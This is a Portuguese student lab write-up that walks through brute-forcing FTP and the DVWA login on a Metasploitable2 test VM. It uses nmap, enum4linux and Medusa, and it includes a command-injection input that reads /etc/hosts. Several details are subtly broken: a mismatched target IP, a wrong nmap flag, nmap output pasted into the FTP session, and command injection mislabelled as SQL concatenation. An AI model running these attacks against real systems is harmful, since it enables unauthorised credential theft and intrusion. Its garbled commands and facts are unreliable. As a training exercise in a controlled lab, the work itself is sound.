Desafio-DIO — Simulando um ataque de Brute-Force (ambiente de teste)

Aviso: este guia é apenas para fins educacionais e deve ser executado somente em ambientes de teste que você controla (por exemplo, VMs locais com Metasploitable e DVWA).

Objetivo

Simular um ataque de brute-force usando Medusa no Kali Linux contra serviços em uma VM vulnerável (Metasploitable2 / DVWA) para fins de aprendizado sobre reconhecimento, enumeração, exploração controlada e mitigação.
Instalação e Configuração:
Necessario instalação do Kali linux e mv metaisploitable2, link: https://sourceforge.net/projects/metasploitable/files/Metasploitable2/

Pré-requisitos

Kali Linux (VM ou máquina física).
Metasploitable2 (VM) — download: https://sourceforge.net/projects/metasploitable/files/Metasploitable2/
DVWA (Damn Vulnerable Web App) instalado na Metasploitable (ou outra VM web vulnerável).
Ferramentas: nmap, enum4linux, medusa (no Kali), ftp (cliente), navegador com DevTools (para inspecionar requests).

Executando os testes: 

Verificação se o ambiente vulnerável está pingando com o Kali Linux, utilizando a  linha de comando: ping -c 3 192.168.56.101 (utilize o ip  que aparece no seu metaisploitable)
Utilizando o nmap para fazer uma enumeração dos serviços, portas abetras e sistema operacional utilizado o comando: nmap -Sv -p 21,22,80,445,139 192.168.56.101
Este comando verifica se as portas 21,22,80,445,139 estão abertas.

Resultado:

Nmap scan report for 192.168.56.101
Host is up (0.00018s latency).

PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
MAC Address: 08:00:27:7A:E3:1E (Oracle VirtualBox virtual NIC)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 28.37 seconds

Verificando se temos acesso a uma das portas utilizando o comando:
ftp 192.168.56.101     (teste na porta ftp)

Resultado:

Connected to 192.168.56.101.
220 (vsFTPd 2.3.4)
Name (192.168.56.101:kali): Nmap scan report for 192.168.56.101
Host is up (0.00018s latency).

Enumeração de usuários:

enum4linux -a 192.168.56.101 | tee enum_output.txt
Este comando consegue devolver todos os usuarios do servidor

Resultado: 

user:[games] rid:[0x3f2]
user:[nobody] rid:[0x1f5]
user:[bind] rid:[0x4ba]
user:[proxy] rid:[0x402]
user:[syslog] rid:[0x4b4]
user:[user] rid:[0xbba]
user:[www-data] rid:[0x42a]
user:[root] rid:[0x3e8]
user:[news] rid:[0x3fa]
user:[postgres] rid:[0x4c0]

Após essas verificaçoes podemos começar a simulação do ataque de Brute Force.

Inicialmente vamos criar uma pequena wordlist(arquivo.txt) para usuarios e senhas utilizando os comandos:
Users:
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt
Password:
echo -e "123456\npasswprd\nqwerty\nmsfadmin" > pass.txt

Ataque de Brute force no serviço ftp utilizando os arquivos criados utilizando medusa:
medusa -h 192.168.50.101 -U users.txt.  -P pass.txt -M ftp -t 6

Resultado:

ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 1 complete) Password: 123456 (1 of 4 complete)
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 1 complete) Password: password (2 of 4 complete)
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 1 complete) Password: msfadmin (1 of 4 complete)
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 4, 1 complete) Password: msfadmin (3 of 4 complete)
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 4, 2 complete) Password: password (2 of

Conseguimos a senha de acesso ao servidor vulneravel.

Utilizando o mesmo ataque agora no site vulnerável.

Primeiro analisamos com a ferramenta de desenvolvedor o Request que o site devolve ao tentar fazer login com alguma senha.
Ex: username: "admin"
password: "11122345"
Login: "Login"

Com esses parametros conseguimos fazer um ataque direcional para o request do site utilizando wordlist com o medusa.
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \        
> -m PAGE: '/dvwa/login.php' \
> -m FORM: 'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6

Dessa forma conseguimos o usuario e senha do site.

Na aba do site Command Execution os dados na variavel username e pwd são concatenados na variável SQL sem nenhuma validação permitindo usar comandos como: 
Ex:
192.168.0.56.101;cat/etc/hosts


MMitigações de falhas de segurança:
Evite o uso de senhas fracas ou padrões previsíveis. Nunca concatene diretamente a entrada do usuário em consultas SQL. Mantenha fechadas as portas que não estão em uso e substitua o protocolo FTP pelo FTPS para garantir a transferência segura de dados.




